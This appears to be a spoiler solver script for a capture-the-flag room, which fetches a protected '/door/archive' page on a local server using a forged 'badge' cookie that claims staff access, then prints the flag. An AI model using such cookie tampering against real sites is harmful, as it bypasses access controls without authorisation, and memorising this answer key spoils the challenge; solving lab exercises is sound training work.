"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

page = requests.get(sys.argv[1] + "/door/archive", cookies={"badge": "name=Guest&access=staff"}, timeout=10).text
print(*re.findall(r"pwnlabs\{\w+\}", page))
